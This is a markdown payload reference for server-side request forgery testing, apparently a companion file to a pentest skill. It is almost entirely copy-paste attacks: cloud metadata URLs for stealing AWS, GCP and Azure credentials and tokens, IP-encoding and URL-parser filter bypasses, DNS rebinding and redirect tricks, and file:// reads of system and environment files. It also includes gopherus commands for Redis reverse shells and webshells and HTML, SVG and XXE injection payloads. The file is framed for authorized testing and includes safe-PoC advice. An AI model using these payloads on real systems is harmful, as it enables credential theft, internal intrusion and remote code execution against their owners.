# SSRF Payload Arsenal — `godmode-ssrf`

Exhaustive, copy-paste payload set. Authorized testing only. Pick by **channel** (full-read / semi-blind / blind) and **client behaviour** (does it follow redirects? set headers? allow non-http schemes? — learn this from the OAST `User-Agent`). `SKILL.md` carries the curated subset and methodology — this is the long tail. Prefer read-only probes; gate credential looting and RCE behind written approval.

Legend: `<id>` = your OAST/collaborator subdomain; `<ROLE>` = IAM role name.

---

## 1. Confirm outbound control (blind-safe)

```text
http://<id>.oast.site/            https://<id>.oast.site/        http://<id>.oast.site:80/
# unique subdomain per injection point → attribute delayed callbacks (queued/async fetchers)
# the callback's User-Agent reveals the client (curl/Go-http-client/Java/python-requests/HeadlessChrome…),
# whether DNS resolved server-side, and whether redirects were followed.
```

## 2. Internal pivot & port scan

```text
http://127.0.0.1/     http://localhost/     http://[::1]/     http://0.0.0.0/
http://127.0.0.1:22/  :6379 :3306 :5432 :9200 :8080 :8500 :2375 :5000 :8081
# response-diff or timing-diff open vs closed = internal port scanner
http://169.254.169.254/     # cloud metadata (below)
http://metadata.google.internal/
```

## 3. AWS EC2 metadata (IMDS)

```text
# IMDSv1 (no token — if reachable, instant temp IAM creds)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/            # list role
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>      # AccessKeyId/SecretAccessKey/Token
http://169.254.169.254/latest/user-data                                      # bootstrap, often secrets
http://169.254.169.254/latest/dynamic/instance-identity/document             # account id, region
http://169.254.169.254/latest/meta-data/instance-id                          # benign proof field

# IMDSv2 (session token). Needs PUT + response-header read, OR gopher raw request.
# Step 1 (PUT, custom header):
PUT http://169.254.169.254/latest/api/token
  Header: X-aws-ec2-metadata-token-ttl-seconds: 21600
# Step 2 (GET, token header):
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
  Header: X-aws-ec2-metadata-token: <token>
# If SSRF is GET-only and cannot set headers, IMDSv2 protects metadata — document it as the
# mitigating control. Where IMDSv2 hop-limit/proxy is misconfigured, see Truffle 2025 bypasses.

# ECS task metadata / container creds (relative creds URI)
http://169.254.170.2/v2/credentials/<uuid>
http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
```

## 4. GCP metadata (header required)

```text
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/attributes/
  Header: Metadata-Flavor: Google
# legacy v1beta1 endpoint sometimes skips the header requirement:
http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json
# IP form if DNS is filtered:
http://169.254.169.254/computeMetadata/v1/… (still needs Metadata-Flavor)
```

## 5. Azure IMDS (header required)

```text
http://169.254.169.254/metadata/instance?api-version=2021-02-01
  Header: Metadata: true
# managed-identity access token for ARM:
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
  Header: Metadata: true
# target other resources (Key Vault, Storage, Graph) by changing resource=
?resource=https://vault.azure.net        ?resource=https://storage.azure.com/
?resource=https://graph.microsoft.com
```

## 6. Other clouds / platforms

```text
http://169.254.169.254/metadata/v1/                         # DigitalOcean
http://169.254.169.254/metadata/v1.json
http://100.100.100.100/latest/meta-data/                    # Alibaba Cloud
http://169.254.169.254/opc/v2/instance/                     # Oracle OCI (Header: Authorization: Bearer Oracle)
http://169.254.169.254/openstack/latest/meta_data.json      # OpenStack
http://169.254.169.254/metadata/v1/maintenance              # various
# Kubernetes (from a pod with SSRF):
https://kubernetes.default.svc/api/v1/namespaces/default/secrets    # needs the pod SA token
http://169.254.169.254/latest/meta-data/   # kubelet/cloud provider creds if node metadata reachable
# Docker socket over gopher/http if exposed on TCP:
http://127.0.0.1:2375/version       http://127.0.0.1:2375/containers/json
```

## 7. Alternative IP encodings (filter bypass)

```text
# 127.0.0.1
http://127.1/            http://127.0.1/        http://0/            http://0.0.0.0/
http://2130706433/       (decimal)              http://0x7f000001/   (hex)
http://0177.0.0.1/       (octal)                http://0x7f.0x0.0x0.0x1/
http://127.0.0.1.nip.io/ http://localtest.me/   http://[::1]/        http://[::ffff:127.0.0.1]/
# 169.254.169.254
http://2852039166/       (decimal)              http://0xA9FEA9FE/   (hex)
http://0251.0376.0251.0376/   (octal)           http://[::ffff:169.254.169.254]/
http://[::ffff:a9fe:a9fe]/    (IPv4-mapped IPv6 hex)
http://169.254.169.254.nip.io/                  http://a9fe-a9fe.sslip.io/
# mixed / enclosed-alphanumeric unicode digits defeat some naive parsers
```

## 8. URL-parser confusion (validator vs HTTP client disagree)

```text
http://expected-host.com@169.254.169.254/           # userinfo: client dials the host after @
http://169.254.169.254#@expected-host.com/          # fragment confusion
http://169.254.169.254\@expected-host.com/          # backslash host
http://expected-host.com%2f%2e%2e@169.254.169.254/  # path/encoding confusion
http://169.254.169.254%2f%2e%2e/                     # dot-segment
http://foo@evil?@169.254.169.254/
http://⓪.⓪.⓪.⓪/                                      # unicode digit lookalikes
http://169.254.169.254：80/                           # fullwidth colon
```

## 9. DNS rebinding (TOCTOU: validate public, fetch internal)

```text
# public services with two A records that alternate:
http://7f000001.c0a80001.rbndr.us/          # 127.0.0.1 <-> 192.168.0.1
http://<pubip-hex>.<internal-hex>.rbndr.us/
http://A.B.C.D.1time.169.254.169.254.<svc>/ # one-time rebind services
# your own authoritative DNS with TTL=0 answering public first, then 169.254.169.254
# Caching-defeat (Spray&Pray4Bind, Azure CVE-2025-29972): many concurrent lookups to win the
# race against resolver caching — spray requests, pray one fetch lands after the flip.
# Confirm: same hostname validated OK, then the fetch resolves internally.
```

## 10. Redirect-based bypass

```text
# host a redirector that validates clean, then 30x to the target:
url=https://your-redirector.test/go     -> 302 Location: http://169.254.169.254/latest/meta-data/
# downgrade scheme on redirect (survives naive http-only allowlists):
                                         -> 302 Location: gopher://127.0.0.1:6379/_...
# chain multiple 30x if the client caps redirect depth loosely
```

## 11. Schemes beyond HTTP

```text
file:///etc/passwd          file:///proc/self/environ      file:///proc/self/cwd/app.py
file:///c:/windows/win.ini
dict://127.0.0.1:6379/info                                 # banner/simple interaction
dict://127.0.0.1:11211/stats                               # memcached
ftp://127.0.0.1/            tftp://127.0.0.1/               ldap://127.0.0.1/
gopher://127.0.0.1:6379/_<url-encoded RESP bytes>          # arbitrary TCP → RCE pivots
```

## 12. Gopher → RCE protocol strings (gate behind approval)

```bash
# Redis: write a cron reverse shell / SSH key / webshell to web root (safe-PoC: write a canary)
python3 gopherus.py --exploit redis
# -> gopher://127.0.0.1:6379/_*1%0d%0a...  (paste into the SSRF url param)
# FastCGI (php-fpm): execute PHP / run a command
python3 gopherus.py --exploit fastcgi
# SMTP: send mail from the internal relay
python3 gopherus.py --exploit smtp
# MySQL (no-auth / trusted localhost), Postgres, memcached, Zabbix — gopherus menu
# Automated:
python3 ssrfmap.py -r request.txt -p url -m readfiles,portscan,redis,fastcgi,networkscan,alibaba,aws,gce,axfr
```

## 13. PDF / headless-Chrome / SVG / document-converter sinks

```html
<!-- injected into HTML that a server renders to PDF/image (wkhtmltopdf, HeadlessChrome, Gotenberg) -->
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"></iframe>
<img src="http://169.254.169.254/latest/meta-data/">
<script>fetch('http://169.254.170.2/v2/credentials/').then(r=>r.text()).then(t=>document.write(t))</script>
<link rel=stylesheet href="http://127.0.0.1:8500/v1/kv/?recurse">
<!-- SVG (ImageMagick/processors) -->
<svg><image href="http://169.254.169.254/latest/meta-data/"/></svg>
<!-- XXE → SSRF (XML/SAML/SOAP parsers) -->
<!DOCTYPE x [<!ENTITY e SYSTEM "http://169.254.169.254/latest/meta-data/">]><x>&e;</x>
```
Note: HeadlessChrome often can't do the IMDSv2 PUT+header dance from JS (CORS/same-origin); IMDSv1 or GET-only metadata is the realistic target there. Gotenberg/Chromium converters have had redirect-based deny-list bypasses (GHSA-chwh-f6gm-r836).

## 14. Non-obvious request-making sinks to hunt

```text
?url= ?uri= ?path= ?dest= ?redirect= ?next= ?feed= ?host= ?to= ?img= ?callback= ?proxy= ?fetch=
webhook / avatar_url / import_from / source_url / logo_url (JSON bodies)
OIDC/SAML discovery & JWKS URLs; SSO metadata URL; OpenID issuer
"test connection" buttons (DB/SMTP/LDAP/S3 host fields)
RSS/Atom/OPML importers; link unfurlers / URL preview; image/PDF proxies; CORS-anywhere endpoints
git/package/registry mirror URLs; webhook retry/replay; analytics pixel config
```

## 15. Safe-PoC checklist

- Blind: one unique DNS/HTTP callback = finding.
- Internal: fetch a benign page (health check / 401 from an admin panel), screenshot the differential.
- Metadata: pull `instance-id`/`ami-id` first; only pull IAM creds with approval, **redact** the secret, note that role name + reachability already proves criticality. Never use looted creds in the account without ROE sign-off.
- Gopher/RCE: write a timestamped canary file or `id` to a log — never destructive.
